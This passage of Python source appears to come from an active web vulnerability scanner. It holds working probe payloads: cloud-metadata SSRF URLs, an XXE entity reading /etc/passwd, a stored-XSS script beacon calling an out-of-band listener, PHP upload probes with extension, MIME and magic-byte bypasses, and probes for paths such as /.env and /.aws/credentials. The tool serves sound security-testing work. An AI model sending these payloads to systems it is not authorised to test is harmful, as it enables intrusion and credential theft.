        # signal, not readable authenticated data. Low, said plainly.
        F.add("Low", "Cross-Origin Resource Sharing (CORS) Misconfiguration", url,
              "Wildcard origin combined with credentials. Browsers "
              "reject credentialed responses under ACAO:*, so this is "
              "not directly exploitable, but the policy is incoherent "
              "and should be an explicit allow-list.",
              proof="ACAO: * with ACAC: true", resp=r, cwe="CWE-942")


# Cloud metadata endpoints, one per provider. The in-band proof is the
# fetched metadata echoed back by the app: each entry's regex matches a
# field that only that provider's metadata service returns, so a match
# proves the server reached that service (not just any 169.254 host).
# AWS was the only provider covered before 4.3; IBM and OpenStack follow
# the same pattern ZAP's active rules added in March 2026 (v80).
# GCP/Azure are deliberately absent: their metadata services require a
# special request header (Metadata-Flavor / Metadata) that an SSRF probe
# cannot make the server send, so no in-band proof is possible there.
CLOUD_METADATA_PROBES = [
    ("AWS EC2",
     "http://169.254.169.254/latest/meta-data/",
     r"(ami-id|instance-id|iam|security-credentials)"),
    ("IBM Cloud",
     "http://169.254.169.254/metadata/v1/instance",
     r'"(crn|network_interfaces)"\s*:'),
    ("OpenStack",
     "http://169.254.169.254/openstack/latest/meta_data.json",
     r'"availability_zone"\s*:'),
]


# ------------------------------------------------------------------ SSRF (OOB)

def ssrf_url(ctx, url):
    """Point URL-ish params at the OOB listener and at the cloud metadata IP.
    OOB hits are resolved in finalize_oob()."""
    client, F = ctx.client, ctx.findings
    for name, orig in params_of(url):
        if name.lower() not in URLISH_NAMES and not orig.startswith(("http://", "https://")):
            continue
        token = ctx.oob.new_token()
        probe_url = ctx.oob.url(token)
        r = client.fetch(with_param(url, name, probe_url))
        ctx.oob_pending.append({
            "token": token, "kind": "SSRF", "url": url, "param": name, "resp": r,
            "payload": probe_url})
        # direct metadata probes (in-band proof if the app echoes the fetch)
        _base_body = client.fetch(url).body or ""
        for provider, meta_url, marker in CLOUD_METADATA_PROBES:
            meta = client.fetch(with_param(url, name, meta_url))
            if meta.status and re.search(marker, meta.body or "") and \
                    not re.search(marker, _base_body):
                F.add("Critical",
                      "Server-Side Request Forgery (cloud metadata)", url,
                      f"Parameter '{name}' made the server fetch the "
                      f"{provider} metadata service and the response was "
                      f"returned.",
                      proof=meta.body[:200], param=name, resp=meta,
                      cwe="CWE-918", payload=meta_url,
                      dedupe_key=("ssrf-cloudmeta", provider, url, name))


def finalize_oob(ctx):
    """After a short wait, turn recorded OOB callbacks into findings."""
    seen_tokens = set()
    for pend in ctx.oob_pending:
        token = pend["token"]
        if token in seen_tokens:
            continue
        hits = ctx.oob.get_hits(token)
        if not hits:
            continue
        seen_tokens.add(token)
        hit = hits[0]
        proof = (f"Target server called back: {hit['method']} {hit['path']} "
                 f"at {hit['time']} (User-Agent: "
                 f"{hit['headers'].get('User-Agent', '?')})")
        if pend["kind"] == "SSRF":
            # Same param already proven in-band (remote content
            # embedded): the OOB callback is the same root cause,
            # not a second Critical.
            if any("Remote File Inclusion" in f["title"]
                   and f["url"] == pend["url"]
                   and f.get("param") == pend["param"]
                   for f in ctx.findings.items):
                continue
            ctx.findings.add(
                "Critical", "Server-Side Request Forgery (out-of-band confirmed)",
                pend["url"],
                f"Parameter '{pend['param']}' made the server issue an HTTP "
                f"request to an attacker-controlled URL. Internal services and "
                f"cloud metadata are reachable from here.",
                proof=proof, param=pend["param"], resp=pend["resp"], cwe="CWE-918",
                payload=pend.get("payload", ""))
        elif pend["kind"] == "XXE":
            ctx.findings.add(
                "High", "XML External Entity (blind, out-of-band confirmed)",
                pend["url"],
                "The XML parser resolved an external entity pointing at an "
                "attacker-controlled server (callback received).",
                proof=proof, param=pend["param"], resp=pend["resp"], cwe="CWE-611",
                payload=pend.get("payload", ""))
        elif pend["kind"] == "BlindXSS":
            ctx.findings.add(
                "High", "Blind Cross-Site Scripting (out-of-band confirmed)",
                pend["url"],
                "A stored payload executed in a browser that then called the "
                "OOB listener — classic admin-panel blind XSS.",
                proof=proof, param=pend["param"], resp=pend["resp"], cwe="CWE-79",
                payload=pend.get("payload", ""))


# ------------------------------------------------------------------ XXE

XXE_TMPL = """<?xml version="1.0"?>
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "{target}"> ]>
<root><v>&xxe;</v></root>"""


def xxe_check(ctx, urls, forms=None):
    client, F = ctx.client, ctx.findings
    # Only probe plausible XML consumers: the site root, form actions, and
    # API/XML-ish paths — POSTing XML at every page creates noise.
    candidates = set()
    parts = urllib.parse.urlsplit(ctx.base)
    root = f"{parts.scheme}://{parts.netloc}"
    candidates.add(root + "/")
    for page_url, form in (forms or []):
        candidates.add(urllib.parse.urljoin(page_url,
                                            form["action"] or page_url).split("?")[0].rstrip("/"))
    for u in urls:
        clean = u.split("?")[0].rstrip("/")
        if any(k in clean.lower() for k in ("api", "xml", "soap", "wsdl", "service", "graphql")):
            candidates.add(clean)
    candidates.discard(root)
    targets = sorted(candidates)[:5]
    for endpoint in targets:
        # in-band file read
        payload = XXE_TMPL.format(target="file:///etc/passwd")
        r = client.fetch(endpoint, method="POST", raw_body=payload.encode(),
                         content_type="application/xml")
        if r.status and re.search(r"root:.*:0:0:", r.body or ""):
            F.add("Critical", "XML External Entity (XXE) Injection", endpoint,
                  "The XML parser resolves external entities; /etc/passwd was "
                  "read and returned.",
                  proof=r.body[r.body.find("root:"):r.body.find("root:") + 120],
                  param="(XML body)", resp=r, cwe="CWE-611", payload=payload)
            continue
        # blind OOB
        token = ctx.oob.new_token()
        payload = XXE_TMPL.format(target=ctx.oob.url(token))
        r = client.fetch(endpoint, method="POST", raw_body=payload.encode(),
                         content_type="application/xml")
        ctx.oob_pending.append({"token": token, "kind": "XXE",
                                "url": endpoint, "param": "(xml body)", "resp": r,
                                "payload": payload})


# ------------------------------------------------------------------ host header

def host_header_check(ctx, base):
    client, F = ctx.client, ctx.findings
    evil = "wscan-evil.example"
    r = client.fetch(base, headers={"Host": evil,
                                    "X-Forwarded-Host": evil})
    if r.status and evil in (r.body or ""):
        # Reflection in page TEXT is not URL building. Proof is the
        # forged host inside a URL-bearing attribute (href/src/action)
        # or the Location header; text-only stays a lead.
        in_url = bool(re.search(
            r"(?:href|src|action|formaction|content)\s*=\s*[\"'][^\"']*"
            + re.escape(evil), r.body or "", re.I)) or \
            evil in r.header("location")
        if in_url:
            F.add("Medium", "Host Header Injection", base,
                  "The application builds absolute URLs from the "
                  "unvalidated Host header — password-reset poisoning / "
                  "cache poisoning vector.",
                  proof=f"Injected host '{evil}' inside a URL in the "
                        "response",
                  resp=r, cwe="CWE-644", payload=evil)
        else:
            F.add("Low", "Host Header Injection", base,
                  "The forged Host value is reflected in page text "
                  "only — no URL built from it was observed. Verify "
                  "password-reset / absolute-URL generation manually "
                  "before reporting host-header injection.",
                  proof=f"Injected host '{evil}' reflected in response "
                        "body text (not in any URL)",
                  resp=r, cwe="CWE-644", payload=evil,
                  confidence="Needs manual confirmation")


# ------------------------------------------------------------------ forms

def smart_value(name, itype):
    """Type-appropriate plausible value: passes server-side validation so
    submissions reach deep code paths instead of bouncing off validators."""
    n = (name or "").lower()
    if itype == "email" or "email" in n or n == "mail":
        return "reconix.tester@example.com"
    if itype == "date" or "dob" in n or "birth" in n or "date" in n:
        return "2000-01-15"
    if itype == "tel" or "phone" in n or "mobile" in n or n == "tel":
        return "+919876543210"
    if "zip" in n or "postal" in n or "pincode" in n or "pin_code" in n:
        return "110001"
    if "otp" in n or "code" in n:
        return "123456"
    if itype == "password" or "pass" in n:
        return "Str0ng!Pass1"
    if itype == "url" or "website" in n or n == "url":
        return "https://example.com"
    if n in ("id", "uid", "pid", "user_id", "page", "limit", "offset"):
        return "1"
    if itype == "number" or "age" in n:
        return "30"
    if "amount" in n or "price" in n:
        return "100"
    if "qty" in n or "quantity" in n or "count" in n:
        return "2"
    if "user" in n:
        return "webscan_user"
    if "name" in n:
        return "Reconix Tester"
    if "comment" in n or "message" in n or "desc" in n or "bio" in n:
        return "Hello, this is a test message."
    if itype == "search" or n in ("q", "query", "search", "keyword"):
        return "test"
    return "test"


def _form_fields(form, override=None):
    data = {}
    for i in form["inputs"]:
        if i["type"] in ("submit", "button", "file"):
            continue
        data[i["name"]] = i["value"] or smart_value(i["name"], i["type"])
    if override:
        data.update(override)
    return data


def _submit_form(client, page_url, form, data):
    action = urllib.parse.urljoin(page_url, form["action"] or page_url)
    if form["method"] == "POST":
        return action, client.fetch(action, method="POST", data=data)
    q = urllib.parse.urlencode(data)
    sep = "&" if "?" in action else "?"
    return action, client.fetch(f"{action}{sep}{q}")


def forms_check(ctx, page_url, form, all_page_urls):
    client, F = ctx.client, ctx.findings
    text_fields = [i["name"] for i in form["inputs"]
                   if i["type"] not in ("submit", "button", "file", "hidden",
                                        "checkbox", "radio")]
    if not text_fields:
        return
    stored_marker = f"{MARK}stored7391"
    for fname in text_fields:
        # unique per field so one form's stored payload can't be attributed
        # to another form that merely views the same page
        stored_marker = f"{MARK}st{uuid.uuid4().hex[:8]}"
        # reflected / error checks (AI ideas join the fixed list when
        # enabled, and go through the same reflection proof)
        _form_payloads = list(XSS_PAYLOADS)
        if getattr(ctx, "ai_budget", None) is not None:
            try:
                for _ap in ai_mod.payload_ideas_for(ctx, "xss", page_url):
                    if _ap not in _form_payloads:
                        _form_payloads.append(_ap)
            except Exception:
                pass
        for payload in _form_payloads:
            action, r = _submit_form(client, page_url, form,
                                     _form_fields(form, {fname: payload}))
            if r.status and _is_html_resp(r) and \
                    _payload_executes(r.body, payload):
                # second, different payload must reflect the same way
                _a2, _r2 = _submit_form(
                    client, page_url, form,
                    _form_fields(form, {fname: XSS_CONFIRM_PAYLOAD}))
                _verified = bool(_r2.status and _is_html_resp(_r2) and
                                 _payload_executes(_r2.body,
                                                   XSS_CONFIRM_PAYLOAD))
                F.add("High", "Cross-Site Scripting (reflected, form)", action,
                      f"Form field '{fname}' on {page_url} reflects the payload "
                      f"unescaped."
                      + ("" if _verified else
                         " A second confirmation payload did not "
                         "reflect — single observation, tentative."),
                      proof=f"Payload reflected: {payload}"
                            + (" | confirmed with a second payload"
                               if _verified else ""),
                      param=fname, resp=r, cwe="CWE-79", payload=payload,
                      confidence="Confirmed" if _verified else "Tentative")
                break
        # negative control: clean submission must not already error
        _ba, _br = _submit_form(client, page_url, form,
                                _form_fields(form, {fname: "test"}))
        _base_err = _sql_error_context(_br.body)
        action, r = _submit_form(client, page_url, form,
                                 _form_fields(form, {fname: "test'"}))
        err = _sql_error_in(r.body)
        if r.status and err and \
                _sql_error_context(r.body) != _base_err:
            F.add("High", "SQL Injection (form, error-based)", action,
                  f"Form field '{fname}' on {page_url} triggers a database error.",
                  proof=f"DB error: {err}", param=fname, resp=r, cwe="CWE-89",
                  payload="test'")
        # stored XSS: submit a payload w/ fetch beacon + marker,
        # then look for the unescaped marker on every known page.
        token = ctx.oob.new_token()
        beacon = (f"<script>fetch('{ctx.oob.url(token)}')"
                  f"</script>{stored_marker}")
        action, r = _submit_form(client, page_url, form,
                                 _form_fields(form, {fname: beacon}))
        ctx.oob_pending.append({"token": token, "kind": "BlindXSS",
                                "url": action, "param": fname, "resp": r,
                                "payload": beacon})
        # Proof is the planted beacon SCRIPT served unescaped — not
        # "marker text somewhere on a page that has some script tag"
        # (an HTML-encoded comment on any scripted page passed that).
        _beacon_tag = beacon.split(stored_marker)[0]
        for u in all_page_urls:
            rr = client.fetch(u)
            if rr.status and _beacon_tag in (rr.body or ""):
                F.add("High", "Cross-Site Scripting (stored)", u,
                      f"Payload submitted via form field '{fname}' on {page_url} "
                      f"persists and is served unescaped on {u}. The request "
                      f"shown is the submission that planted it.",
                      proof=f"Stored marker {stored_marker} present unescaped on {u}",
                      param=fname, resp=r, cwe="CWE-79", payload=beacon)
                break
        # second-order SQLi: plant a quote, then hunt for a NEW SQL
        # error on pages that were clean during the crawl — the stored
        # value is being embedded in a query somewhere else.
        if fname == text_fields[0]:
            # serialize across concurrent form workers, and probe once
            # per scan: parallel plants would attribute each other's
            # stored values to the wrong form
            _so_lock = getattr(ctx, "_so_lock", None)
            if _so_lock is None:
                ctx._so_lock = _so_lock = threading.Lock()
            with _so_lock:
                if not getattr(ctx, "_so_done", False):
                    _submit_form(client, page_url, form, _form_fields(
                        form, {fname: "wscan2ndok"}))
                    _pre = set()
                    for u in all_page_urls:
                        rr0 = client.fetch(u)
                        if rr0.status and _sql_error_in(rr0.body):
                            _pre.add(u)
                    _submit_form(client, page_url, form, _form_fields(
                        form, {fname: "wscan2nd'"}))
                    for u in all_page_urls:
                        if u in _pre or u in getattr(
                                ctx, "baseline_error_urls", set()):
                            continue
                        rr = client.fetch(u)
                        err = _sql_error_in(rr.body)
                        if rr.status and err:
                            F.add(
                                "High", "Second-Order SQL Injection", u,
                                f"A value planted via form field "
                                f"'{fname}' on {page_url} later triggers "
                                f"a database error on {u} — the stored "
                                f"value reaches a SQL query unsafely "
                                f"(second-order injection).",
                                proof=f"DB error after plant: {err}",
                                param=fname, resp=rr, cwe="CWE-89",
                                payload="wscan2nd'")
                            ctx._so_done = True
                            break
                    # leave the app as we found it
                    _submit_form(client, page_url, form, _form_fields(
                        form, {fname: "wscan2ndok"}))


# ------------------------------------------------------------------ file upload

def upload_check(ctx, page_url, form):
    client, F = ctx.client, ctx.findings
    file_fields = [i["name"] for i in form["inputs"] if i["type"] == "file"]
    if not file_fields:
        return
    action = urllib.parse.urljoin(page_url, form["action"] or page_url)
    marker = "WSUPLOAD7391"
    plain_fields = _form_fields(form)
    for ff in file_fields:
        # 1) plain text upload — is it web-accessible afterwards?
        fname = f"wscan_{marker}.txt"
        r = client.fetch_multipart(action, plain_fields,
                                   {ff: (fname, marker, "text/plain")})
        found = _locate_upload(ctx, action, fname, marker)
        if found:
            F.add("Medium", "File Upload — unrestricted file stored web-accessible",
                  found,
                  "An uploaded text file can be retrieved over HTTP. If script "
                  "types are also accepted this becomes RCE.",
                  proof=f"GET {found} returned the marker {marker}",
                  param=ff, resp=r, cwe="CWE-434")
        # 2) script upload — execution?
        sname = "wscan_shell.php"
        code = f"<?php echo \"WS\" . (7331*7); ?>"
        r = client.fetch_multipart(action, plain_fields,
                                   {ff: (sname, code, "application/x-php")})
        found = _locate_upload(ctx, action, sname, "51317")
        if found:
            F.add("Critical", "File Upload — Remote Code Execution", found,
                  "An uploaded PHP file executes on the server "
                  "(7331*7 was computed to 51317). Full server compromise.",
                  proof=f"GET {found} -> 51317", param=ff, resp=r, cwe="CWE-434")
            continue
        dbl = "wscan_shell.php.txt"
        r = client.fetch_multipart(action, plain_fields,
                                   {ff: (dbl, code, "text/plain")})
        found = _locate_upload(ctx, action, dbl, "51317")
        if found:
            F.add("Critical", "File Upload — Remote Code Execution (double ext)",
                  found, "A .php.txt upload is executed as PHP by the server.",
                  proof=f"GET {found} -> 51317", param=ff, resp=r, cwe="CWE-434")
            continue
        # 3) extension bypass variants — servers that block .php but still
        # run other PHP-mapped extensions or case variants of it.
        for ext, label in (("php5", "File Upload — Remote Code Execution (.php5)"),
                           ("phtml", "File Upload — Remote Code Execution (.phtml)"),
                           ("PHP", "File Upload — Remote Code Execution (uppercase extension)")):
            vname = f"wscan_shell.{ext}"
            r = client.fetch_multipart(action, plain_fields,
                                       {ff: (vname, code, "application/x-php")})
            found = _locate_upload(ctx, action, vname, "51317")
            if found:
                F.add("Critical", label, found,
                      f"An uploaded .{ext} file executes on the server "
                      "(7331*7 was computed to 51317). Full server compromise.",
                      proof=f"GET {found} -> 51317", param=ff, resp=r, cwe="CWE-434")
                break
        # 4) content-type bypass — the server checks the declared MIME type
        # instead of the extension, so the same .php file passes as an image.
        r = client.fetch_multipart(action, plain_fields,
                                   {ff: (sname, code, "image/jpeg")})
        found = _locate_upload(ctx, action, sname, "51317")
        if found:
            F.add("Critical", "File Upload — Remote Code Execution (content-type bypass)",
                  found, "A .php file declared as image/jpeg executes on the "
                  "server (7331*7 was computed to 51317). Full server compromise.",
                  proof=f"GET {found} -> 51317", param=ff, resp=r, cwe="CWE-434")
            continue
        # 5) magic-byte bypass — a GIF header fools signature checks while
        # the PHP block still executes.
        gcode = "GIF89a\n" + code
        r = client.fetch_multipart(action, plain_fields,
                                   {ff: (sname, gcode, "image/gif")})
        found = _locate_upload(ctx, action, sname, "51317")
        if found:
            F.add("Critical", "File Upload — Remote Code Execution (magic-byte bypass)",
                  found, "A .php file with a GIF89a header executes on the "
                  "server (7331*7 was computed to 51317). Full server compromise.",
                  proof=f"GET {found} -> 51317", param=ff, resp=r, cwe="CWE-434")


def _locate_upload(ctx, action, fname, needle):
    parts = urllib.parse.urlsplit(action)
    root = f"{parts.scheme}://{parts.netloc}"
    adir = parts.path.rsplit("/", 1)[0]
    candidates = [f"{root}/uploads/{fname}", f"{root}/upload/{fname}",
                  f"{root}/files/{fname}", f"{root}{adir}/{fname}",
                  f"{root}/static/uploads/{fname}", f"{root}/media/{fname}",
                  f"{root}/{fname}"]
    for cand in candidates:
        r = ctx.client.fetch(cand)
        if r.status == 200 and needle in (r.body or ""):
            return cand
    return ""


# ------------------------------------------------------------------ DOM XSS (static source->sink)

DOM_SOURCES = [r"location\s*\.\s*(hash|search|href|pathname)", r"document\s*\.\s*(URL|documentURI|referrer)",
               r"window\s*\.\s*name", r"localStorage", r"sessionStorage",
               r"\.postMessage\s*\("]
DOM_SINKS = [r"\.innerHTML\s*=", r"\.outerHTML\s*=", r"document\s*\.\s*write\s*\(",
             r"eval\s*\(", r"insertAdjacentHTML\s*\(", r"\$\s*\([^)]*\)\s*\.\s*html\s*\(",
             r"setTimeout\s*\(\s*['\"]", r"\.src\s*=.*location"]


def dom_xss_check(ctx, pages, js_urls):
    client, F = ctx.client, ctx.findings
    blobs = []  # (label, text)
    for url, resp in pages:
        for m in re.finditer(r"<script[^>]*>(.*?)</script>", resp.body or "",
                             re.S | re.I):
            if m.group(1).strip():
                blobs.append((url, m.group(1)))
    for js in js_urls[:10]:
        r = client.fetch(js)
        if r.status == 200 and r.body:
            blobs.append((js, r.body))
    for label, code in blobs:
        srcs = [p for p in DOM_SOURCES if re.search(p, code)]
        sinks = [p for p in DOM_SINKS if re.search(p, code)]
        if srcs and sinks:
            line_no = 1
            for i, line in enumerate(code.splitlines(), 1):
                if any(re.search(p, line) for p in DOM_SINKS):
                    line_no = i
                    break
            F.add("Medium", "DOM XSS (potential, source→sink)", label,
                  "Client-side code reads attacker-controllable data and passes "
                  "it to a dangerous sink without sanitization (static analysis; "
                  "confirm in a browser).",
                  proof=f"sources={len(srcs)} sinks={len(sinks)}; sink near line "
                        f"{line_no}: {code.splitlines()[line_no-1].strip()[:140]}",
                  confidence="Needs manual confirmation", cwe="CWE-79")


# ------------------------------------------------------------------ headers / cookies / misc

SECURITY_HEADERS = {
    "content-security-policy": ("Medium", "No restriction on script sources; amplifies any XSS."),
    "x-frame-options": ("Low", "Page can be framed — clickjacking."),
    "x-content-type-options": ("Low", "MIME sniffing possible."),
    "strict-transport-security": ("Low", "No forced HTTPS upgrade."),
    "referrer-policy": ("Info", "Full URLs may leak to third parties."),
    "permissions-policy": ("Info", "Browser features not restricted."),
}


def _parse_csp_directives(value):
    """One CSP header value -> {directive: [values]} (names lowercased).
    A directive with no values maps to []."""
    out = {}
    for part in (value or "").split(";"):
        tokens = part.strip().split()
        if not tokens:
            continue
        out[tokens[0].lower()] = tokens[1:]
    return out


def csp_directives_check(ctx, pages):
    """Audit a PRESENT Content-Security-Policy for weak directives
    (ZAP passive rules v80, 2 Dec 2026). A missing CSP header is
    already covered by SECURITY_HEADERS above; this only runs when a
    policy exists. base-uri and form-action do NOT fall back to
    default-src, so a missing directive is a real gap, not a default.
    No new requests: the header already fetched is audited. Only
    header policies are read — a <meta> CSP is a known gap, not
    covered here."""
    F = ctx.findings
    if not pages:
        return
    url, resp = pages[0]
    values = [v for k, v in resp.raw_headers
              if k.lower() == "content-security-policy"]
    if not values and resp.header("content-security-policy"):
        values = [resp.header("content-security-policy")]
    if not values:
        return
    directives = {}
    for v in values:
        for name, vals in _parse_csp_directives(v).items():
            directives.setdefault(name, vals)
    if "base-uri" not in directives:
        F.add("Low", "CSP Missing base-uri Directive", url,
              "The Content-Security-Policy has no base-uri directive, "
              "so an attacker who can inject a <base> tag can redirect "
              "every relative link, form and script on the page to their "
              "own site. Add base-uri 'self' (or 'none').",
              proof="CSP present without a base-uri directive",
              resp=resp, dedupe_key=("csp", "base-uri"), cwe="CWE-693")
    elif "*" in directives["base-uri"]:
        F.add("Low", "CSP Wildcard base-uri Directive", url,
              "The Content-Security-Policy allows any base URI "
              "(base-uri *), so an injected <base> tag can redirect "
              "every relative link, form and script on the page to any "
              "site. Restrict it to base-uri 'self' (or 'none').",
              proof="CSP base-uri value: *",
              resp=resp, dedupe_key=("csp", "base-uri-wildcard"),
              cwe="CWE-693")
    if "form-action" not in directives:
        F.add("Low", "CSP Missing form-action Directive", url,
              "The Content-Security-Policy has no form-action directive, "
              "so forms on the page can be submitted to any site — an "
              "injected form can send credentials or other data to an "
              "attacker's server. Add form-action 'self'.",
              proof="CSP present without a form-action directive",
              resp=resp, dedupe_key=("csp", "form-action"), cwe="CWE-693")
    script_src = directives.get("script-src", [])
    if "'wasm-unsafe-eval'" in script_src:
        F.add("Info", "CSP Allows wasm-unsafe-eval", url,
              "The Content-Security-Policy allows 'wasm-unsafe-eval' in "
              "script-src, which lets compiled WebAssembly code use "
              "eval-style execution — a feature most sites never need. "
              "Remove it unless WebAssembly eval is genuinely required.",
              proof="CSP script-src contains 'wasm-unsafe-eval'",
              resp=resp, dedupe_key=("csp", "wasm-unsafe-eval"),
              cwe="CWE-693")


def headers_check(ctx, pages):
    F = ctx.findings
    if not pages:
        return
    url, resp = pages[0]
    for name, (sev, why) in SECURITY_HEADERS.items():
        if name not in resp.headers:
            if name == "strict-transport-security" and not url.startswith("https"):
                sev = "Info"
            F.add(sev, f"Security Header Missing: {name}", url,
                  why, resp=resp, dedupe_key=("hdr", name), cwe="CWE-693")
    csp_directives_check(ctx, pages)
    server = resp.header("server")
    if server and re.search(r"\d+\.\d+", server):
        F.add("Info", "Version Disclosure: Server header", url,
              f"Server banner discloses version: {server}",
              resp=resp, dedupe_key=("server",), cwe="CWE-200")
    powered = resp.header("x-powered-by")
    if powered:
        F.add("Low", "Version Disclosure: X-Powered-By", url,
              f"X-Powered-By discloses: {powered}",
              resp=resp, dedupe_key=("powered",), cwe="CWE-200")
    for cname, cval in ctx.client.cookies():
        pass  # flags audited from raw Set-Cookie below
    seen_cookies = set()
    for _u, r in pages:
        for k, v in r.raw_headers:
            if k.lower() != "set-cookie":
                continue
            name = v.split("=")[0].strip()
            if name in seen_cookies:
                continue
            seen_cookies.add(name)
            low = v.lower()
            if "httponly" not in low:
                F.add("Low", "Cookie Missing HttpOnly", _u,
                      f"Cookie '{name}' is readable from JavaScript.",
                      param=f"cookie:{name}", resp=r,
                      dedupe_key=("cookie", name, "httponly"), cwe="CWE-1004")
            if _u.startswith("https") and "secure" not in low:
                F.add("Low", "Cookie Missing Secure Flag", _u,
                      f"Cookie '{name}' may travel over plain HTTP.",
                      param=f"cookie:{name}", resp=r,
                      dedupe_key=("cookie", name, "secure"), cwe="CWE-614")
            if "samesite" not in low:
                F.add("Info", "Cookie Missing SameSite", _u,
                      f"Cookie '{name}' has no SameSite attribute.",
                      param=f"cookie:{name}", resp=r,
                      dedupe_key=("cookie", name, "samesite"), cwe="CWE-1275")


SENSITIVE_PATHS = [
    ("/.env", "Critical"), ("/.git/HEAD", "High"), ("/.git/config", "High"),
    ("/.svn/entries", "Medium"), ("/phpinfo.php", "Medium"),
    ("/backup.zip", "High"), ("/backup.tar.gz", "High"), ("/db.sql", "High"),
    ("/database.sql", "High"), ("/config.php.bak", "Medium"),
    ("/wp-config.php.bak", "High"), ("/.DS_Store", "Low"),
    ("/server-status", "Low"), ("/actuator/env", "High"),
    ("/actuator/health", "Info"), ("/swagger-ui.html", "Info"),
    ("/swagger-ui/", "Info"), ("/api-docs", "Info"),
    ("/.aws/credentials", "Critical"), ("/debug", "Low"),
    ("/elmah.axd", "Medium"), ("/trace.axd", "Medium"),
    ("/web.config", "Medium"), ("/composer.json", "Low"),
    ("/package.json", "Low"), ("/Dockerfile", "Low"),
    ("/.well-known/security.txt", "Info"),
]

DISCOVERY_WORDS = ["admin", "administrator", "login", "dashboard", "panel",
                   "cpanel", "api", "api/v1", "graphql", "uploads", "upload",
                   "files", "backup", "backups", "config", "test", "dev",
                   "staging", "old", "temp", "private", "internal", "console",
                   "manager", "portal", "user", "users", "account", "register",
                   "phpmyadmin", "adminer", "db", "database", "logs", "log"]


CONTENT_VALIDATORS = {
    "/db.sql": lambda r: re.search(r"(?i)insert into|create table|"
                                  r"-- .*dump|lock tables", r.body or ""),
    "/database.sql": lambda r: re.search(r"(?i)insert into|create table|"
                                        r"-- .*dump|lock tables",
                                        r.body or ""),
    "/backup.zip": lambda r: "zip" in r.header("content-type", "")
                             or (r.body or "")[:2] == "PK",
    "/backup.tar.gz": lambda r: "gzip" in r.header("content-type", "")
                                or "octet-stream" in r.header(
                                    "content-type", ""),
    "/phpinfo.php": lambda r: "PHP Version" in (r.body or "")
                              or "phpinfo()" in (r.body or ""),
    "/.git/HEAD": lambda r: "ref:" in (r.body or ""),
    "/.env": lambda r: re.search(r"^\w+=", r.body or "", re.M),
    "/.aws/credentials": lambda r: "[" in (r.body or ""),
    "/.git/config": lambda r: "[core]" in (r.body or "")
    or "repositoryformatversion" in (r.body or ""),
    "/.svn/entries": lambda r: bool(re.match(
        r"\s*\d+\s*\n", r.body or "")) or "svn:" in (r.body or ""),
    "/config.php.bak": lambda r: "<?php" in (r.body or ""),
    "/wp-config.php.bak": lambda r: "<?php" in (r.body or "")
    or "DB_NAME" in (r.body or ""),
    "/.DS_Store": lambda r: "Bud1" in (r.body or ""),
    "/server-status": lambda r: "Apache Server Status" in (r.body or "")
    or "Server uptime" in (r.body or ""),
    "/actuator/env": lambda r: "propertySources" in (r.body or "")
    or "activeProfiles" in (r.body or ""),
    "/actuator/health": lambda r: '"status"' in (r.body or ""),
    "/swagger-ui.html": lambda r: "swagger" in (r.body or "").lower(),
    "/swagger-ui/": lambda r: "swagger" in (r.body or "").lower(),
    "/api-docs": lambda r: '"paths"' in (r.body or "")
    or '"openapi"' in (r.body or "") or '"swagger"' in (r.body or ""),
    "/elmah.axd": lambda r: "elmah" in (r.body or "").lower()
    or "Error Log" in (r.body or ""),
    "/trace.axd": lambda r: "Application Trace" in (r.body or ""),
    "/web.config": lambda r: "<configuration" in (r.body or ""),
    "/composer.json": lambda r: '"require"' in (r.body or "")
    or '"name"' in (r.body or ""),
    "/package.json": lambda r: '"name"' in (r.body or "")
    or '"dependencies"' in (r.body or ""),
    "/Dockerfile": lambda r: bool(re.search(
        r"(?im)^\s*FROM\s+\S+", r.body or "")),
    "/.well-known/security.txt": lambda r: "Contact:" in (r.body or ""),
    "/debug": lambda r: bool(re.search(
        r"(?i)debug|stack ?trace|werkzeug|django", r.body or "")),
}


def discovery_check(ctx, base, extra_paths=None, seed_dirs=None):
    client, F = ctx.client, ctx.findings
    cal = getattr(ctx, "calibrator", None)
    parts = urllib.parse.urlsplit(base)
    root = f"{parts.scheme}://{parts.netloc}"
    base_status = client.fetch(root + "/wscan-nonexistent-7391").status
    for path, sev in SENSITIVE_PATHS:
        r = client.fetch(root + path)
        if r.status == 200 and r.body:
            if cal and cal.is_soft404(r):
                continue  # the app's 'not found' page wearing a 200
            validator = CONTENT_VALIDATORS.get(path)
            if validator is not None and not validator(r):
                continue  # right status, wrong content — not the real file
            F.add(sev, f"Sensitive File Exposed: {path}", root + path,
                  "This file is reachable by anyone and can leak credentials, "
                  "source structure or configuration.",
                  proof=r.body[:160].replace("\n", " "), resp=r, cwe="CWE-538")
    for word in DISCOVERY_WORDS:
        url = f"{root}/{word}"
        if any(url == root + p for p, _ in SENSITIVE_PATHS):
            continue
        r = client.fetch(url)
        if r.status not in (200, 301, 302, 401, 403):
            continue
        if cal and r.status == 200 and cal.is_soft404(r):
            continue
        if r.status == base_status and r.status != 200:
            continue
        F.add("Info", f"Discovered Content: /{word}", url,
              f"Path exists (HTTP {r.status}). Review whether it should be "
              f"publicly reachable.", resp=r, cwe="CWE-538")
    for word in (extra_paths or []):
        url = f"{root}/{word}"
        r = client.fetch(url)
        if r.status not in (200, 301, 302, 401, 403):
            continue
        if cal and r.status == 200 and cal.is_soft404(r):
            continue
        if r.status == base_status and r.status != 200:
            continue
        F.add("Info", f"Discovered Content: /{word}", url,
              f"Path exists (HTTP {r.status}). This candidate was "
              f"LEARNED from the site's own vocabulary (URLs, fields, "
              f"scripts) rather than a fixed wordlist. Review whether "
              f"it should be publicly reachable.",
              resp=r, cwe="CWE-538")

    # ---- recursion: brute-force INSIDE every directory found, and
    # hand the live pages back so the engine scans them for vulns too.
    # One extra pass over the root words captures their statuses:
    # directories (extensionless hits that are not soft-404s) seed the
    # depth-2 sweep, and every real 200 becomes scannable surface.
    discovered = []
    root_status = {}
    for word in DISCOVERY_WORDS:
        r = client.fetch(f"{root}/{word}")
        root_status[word] = r
    dirs = set(seed_dirs or [])
    for word, r in root_status.items():
        if r.status == 200 and not (cal and cal.is_soft404(r)):
            discovered.append(f"{root}/{word}")
        if "/" in word or "." in word:
            continue
        if r.status in (200, 301, 302, 401, 403) and not (
                cal and r.status == 200 and cal.is_soft404(r)):
            dirs.add(word)
    probes = 0
    for d in sorted(dirs)[:12]:
        for word in DISCOVERY_WORDS:
            if probes >= 420 or ctx.stop.is_set():
                break
            probes += 1
            url = f"{root}/{d}/{word}"
            r = client.fetch(url)
            if r.status not in (200, 301, 302, 401, 403):
                continue
            if cal and r.status == 200 and cal.is_soft404(r):
                continue
            if r.status == base_status and r.status != 200:
                continue
